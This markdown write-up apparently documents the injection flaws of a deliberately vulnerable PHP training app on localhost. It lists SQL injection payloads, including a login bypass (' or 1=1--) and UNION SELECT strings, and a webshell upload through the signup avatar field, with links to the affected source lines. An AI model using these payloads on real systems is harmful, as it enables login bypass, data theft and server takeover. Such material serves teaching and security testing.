# A1 Injection
## SQL Injection

### URL: http://localhost/mva/login.php
* **Method:** POST
* **Parameter:** password, username
* **Payload:** ' or 1=1--'
* **Related Files:** [login.php](../blob/master/login.php) (32) & [libs/User.php](../blob/master/libs/User.php) (67)

### URL: http://localhost/mva/post.php
* **Method:** POST
* **Parameter:** title, content, user_id
* **Payload:** '
* **Related Files:** [post.php](../blob/master/post.php) (26-28) & [libs/Article.php](../blob/master/libs/Article.php) (98-102)

### URL: http://localhost/mva/search.php
* **Method:** GET
* **Parameter:** q
* **Payload:** '
* **Related File:** [search.php](../blob/master/search.php) (31)

### URL: http://localhost/mva/comment.php
* **Method:** GET
* **Parameter:** article_id
* **Payload:** 20+union+select+2,3,version(),5,6
* **Related Files:** [comment.php](../blob/master/comment.php) (37) & [libs/Article.php](../blob/master/libs/Article.php) (24,82)

### URL: http://localhost/mva/comment.php
* **Method:** POST
* **Parameter:** comment, article_id
* **Payload:** '
* **Related Files:** [comment.php](../blob/master/comment.php) (69) & [libs/Comment.php](../blob/master/libs/Comment.php) (61)

### URL: http://localhost/mva/article.php
* **Method:** GET
* **Parameter:** id
* **Payload:** 3'+union+all+select+1,version(),3,4--+ll'
* **Related Files:** [article.php](../blob/master/article.php) (28,44) & [libs/Article.php](../blob/master/libs/Article.php) (24,82)

### URL: http://localhost/mva/signup.php
* **Method:** POST
* **Parameter:** username, password
* **Payload:** '
* **Related File:** [signup](../blob/master/signup.php) (67)

## File Injection
### URL: http://localhost/mva/signup.php
* **Method:** POST
* **Parameter:** avatar
* **Payload:** webshell
* **Related File:** [signup](../blob/master/signup.php) (55-58)
